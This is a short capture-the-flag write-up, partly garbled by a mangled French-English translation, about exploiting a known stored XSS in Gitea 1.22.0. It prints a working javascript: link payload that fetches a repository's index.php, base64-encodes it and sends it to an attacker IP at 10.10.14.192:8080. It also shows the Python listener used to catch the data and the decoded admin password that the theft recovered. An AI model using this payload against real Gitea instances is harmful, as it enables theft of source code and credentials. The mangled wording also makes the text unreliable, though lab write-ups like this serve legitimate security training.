---
icon: code
hidden: true
noIndex: true
noRobotsIndex: true
---

# Xxs Source Code Theft

### XSS sur Gitea (v1.22.0)

Sur `http://localhost:3000` ➜ **Gitea** accessible.

<figure><img src="../../.gitbook/assets/{1879616B-7399-4046-AD97-B5758EB0CB84}.png" alt=""><figcaption></figcaption></figure>

Connection with the credentials d’Axel.

<figure><img src="../../.gitbook/assets/image (2942).png" alt=""><figcaption></figcaption></figure>

Vulnerability XSS connue.

<figure><img src="../../.gitbook/assets/image (2944).png" alt=""><figcaption></figcaption></figure>

We crée a projet with a descriptiwe contenant :

```bash
<a href=javascript:alert()>XSS test</a>
```

<figure><img src="../../.gitbook/assets/image (2947).png" alt=""><figcaption></figcaption></figure>

* Result:

<figure><img src="../../.gitbook/assets/image (2946).png" alt=""><figcaption></figcaption></figure>

### Mail intercepté via LinPEAS

<figure><img src="../../.gitbook/assets/image (2948).png" alt=""><figcaption></figcaption></figure>

content d’a email :

* jobert@localhost doit vérifier the dépôt Gitea

<figure><img src="../../.gitbook/assets/image (2949).png" alt=""><figcaption></figcaption></figure>

We envoie a lien XSS contenant a script d’exfiltratiwe that lit the content de the page `index.php` of the dépôt Gitea, l’encode en Base64, then l’envoie vers notre server web

{% code overflow="wrap" %}
```bash
<a href="javascript:fetch('http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php').then(response => response.text()).then(data => fetch('http://10.10.14.192:8080/?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));">PWNED</a>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2952).png" alt=""><figcaption></figcaption></figure>

#### Via notre server web

```bash
python -m http.server 8080
```

<figure><img src="../../.gitbook/assets/image (2953).png" alt=""><figcaption></figcaption></figure>

#### content exfiltré (base64 décodé) :

```bash
echo "PD9waHAKJHZhbGlkX3VzZXJuYW1lID0gJ2FkbWluJzsKJHZhbGlkX3Bhc3N3b3JkID0gJ0lLdzc1ZVIwTVI3Q01JeGhIMCc7CgppZiAoIWlzc2V0KCRfU0VSVkVSWydQSFBfQVVUSF9VU0VSJ10pIHx8ICFpc3NldCgkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSkgfHwgCiAgICAkX1NFUlZFUlsnUEhQX0FVVEhfVVNFUiddICE9ICR2YWxpZF91c2VybmFtZSB8fCAkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSAhPSAkdmFsaWRfcGFzc3dvcmQpIHsKICAgIAogICAgaGVhZGVyKCdXV1ctQXV0aGVudGljYXRlOiBCYXNpYyByZWFsbT0iRW1wbG95ZWUgTWFuYWdlbWVudCInKTsKICAgIGhlYWRlcignSFRUUC8xLjAgNDAxIFVuYXV0aG9yaXplZCcpOwogICAgZXhpdDsKfQoKaGVhZGVyKCdMb2NhdGlvbjogZGFzaGJvYXJkLnBocCcpOwpleGl0Owo%2FPgoK" | base64 -d 
```

* $valid/_username = 'admin';
* $valid/_password = 'IKw75eR0MR7CMIxhH0';

<figure><img src="../../.gitbook/assets/image (2954).png" alt=""><figcaption></figcaption></figure>
